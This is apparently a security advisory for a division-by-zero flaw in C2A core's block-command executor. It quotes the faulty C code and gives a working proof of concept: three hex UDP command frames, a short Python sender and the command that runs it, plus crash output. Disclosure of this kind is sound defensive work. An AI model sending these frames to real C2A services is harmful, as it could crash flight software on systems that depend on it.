### Overview

- Vendor : ISSL, The University of Tokyo
- Product : C2A core
- Version : 3.10.1, commit e4bd719
- Vulnerability Class : Division by Zero (CWE-369)

### Description

A vulnerability was identified in the block-command executor of C2A core (version 3.10.1, commit e4bd719). `BCE_rotate_block_cmd_()` advances `next_cmd` and evaluates `next_cmd % BCT_get_bc_length(block)` without checking that the block contains at least one command. A cleared block has length zero, but it can still be activated because `BCE_activate_block()` accepts the state where the block length equals the current command position, both zero. Three UDP command frames sent to the same service instance are sufficient to clear block 1, activate it and rotate it. The third command raises SIGFPE in the command-dispatch path and terminates the service.

### Vulnerability details

`TlmCmd/block_command_table.c:438-448` — clearing a block sets its command position to zero and its length to zero:

```c
BCT_ACK BCT_clear_block(const bct_id_t block)
{
  if (block >= BCT_MAX_BLOCKS) return BCT_INVALID_BLOCK_NO;

  block_command_table_.pos.block = block;
  block_command_table_.pos.cmd = 0;
  BCT_set_bc_length_(block, 0);

  BCE_clear_block(block);

  return BCT_SUCCESS;
}
```

`TlmCmd/block_command_executor.c:128-146` — activation compares the zero length with `pos.cmd`, which is also zero, and sets `is_active`:

```c
if (BCT_get_bc_length(block) != block_command_table->pos.cmd)
{
  return BCT_DEFECTIVE_BLOCK;
}

bc_exe_params->is_active = 1;
```

`TlmCmd/block_command_executor.c:226-253` — the rotation path checks only the active flag and a nonzero interval. It then performs the modulo operation without checking the block length:

```c
if (!bc_exe_params->is_active) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);
if (bc_exe_params->rotate.interval == 0) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);

++bc_exe_params->rotate.counter;
if (bc_exe_params->rotate.counter < bc_exe_params->rotate.interval)
{
  BCE_set_bc_exe_params_(block, bc_exe_params);
  return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS);
}

bc_exe_params->rotate.counter = 0;

++bc_exe_params->rotate.next_cmd;
bc_exe_params->rotate.next_cmd %= BCT_get_bc_length(block);
```

After activation, `rotate.interval` is 1 and `rotate.next_cmd` is 0, so the first rotation reaches the modulo operation with a zero divisor.

### PoC

The command codes in the frames below are the ones of the `src_user` configuration of the AOBC flight software repository `ut-issl/c2a-aobc` used for the reproduction. The `minimum_user` example configuration bundled with the core registers the same commands under different codes: `BCT_CLEAR_BLOCK` 0x0019 → 0x0023, `BCE_ACTIVATE_BLOCK` 0x001E → 0x0028, `BCE_ROTATE_BLOCK` 0x0021 → 0x002B.

Send the following three raw UDP frames, in order, to the C2A command service on the same instance. Wait for the four-byte acknowledgement after each of the first two frames.

| step | command | frame hex | acknowledgement |
|---|---|---|---|
| 1 | `BCT_CLEAR_BLOCK`, block 1 | `190002000001` | `00000000` |
| 2 | `BCE_ACTIVATE_BLOCK` | `1e000000` | `00000000` |
| 3 | `BCE_ROTATE_BLOCK`, block 1 | `210002000001` | none |

Each frame consists of a little-endian command ID, a little-endian parameter length and the parameter bytes. The attached `poc/step1_clear.bin`, `poc/step2_activate.bin` and `poc/step3_rotate.bin` contain exactly these bytes. A minimal sender is:

```python
import socket
import sys
import time

port = int(sys.argv[1])
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(1.0)
for path in sys.argv[2:]:
    sock.sendto(open(path, "rb").read(), ("127.0.0.1", port))
    try:
        print(path, sock.recv(4096).hex())
    except socket.timeout:
        print(path, "timeout")
    time.sleep(0.15)
```

Run it with the three files in the listed order:

```bash
python poc/send_steps.py 22561 poc/step1_clear.bin poc/step2_activate.bin poc/step3_rotate.bin
```

### Observation

The first two commands return success acknowledgements. No acknowledgement is received for the third, and the process terminates with signal 8:

```json
{
  "commands": [
    {"name": "BCT_CLEAR_BLOCK", "frame_hex": "190002000001", "ack_hex": "00000000"},
    {"name": "BCE_ACTIVATE_BLOCK", "frame_hex": "1e000000", "ack_hex": "00000000"},
    {"name": "BCE_ROTATE_BLOCK", "frame_hex": "210002000001", "ack_hex": null}
  ],
  "returncode": -8,
  "signal": 8
}
```

GDB stops at the `div` instruction in `BCE_rotate_block_cmd_()` with `rdx=0`; the block length returned by `BCT_get_bc_length(1)` is zero. The backtrace passes through `Cmd_BCE_ROTATE_BLOCK`, `CA_execute_cmd`, `PH_dispatch_command` and the UDP command handler, tying the SIGFPE to the third command.

The following capture shows the actual replay and the diagnostic output described above.

![SIGFPE during empty-block rotation](image/empty_block_rotate_divzero/poc_20261221.png)

### References

- https://github.com/ut-issl/c2a-core (C2A core upstream)
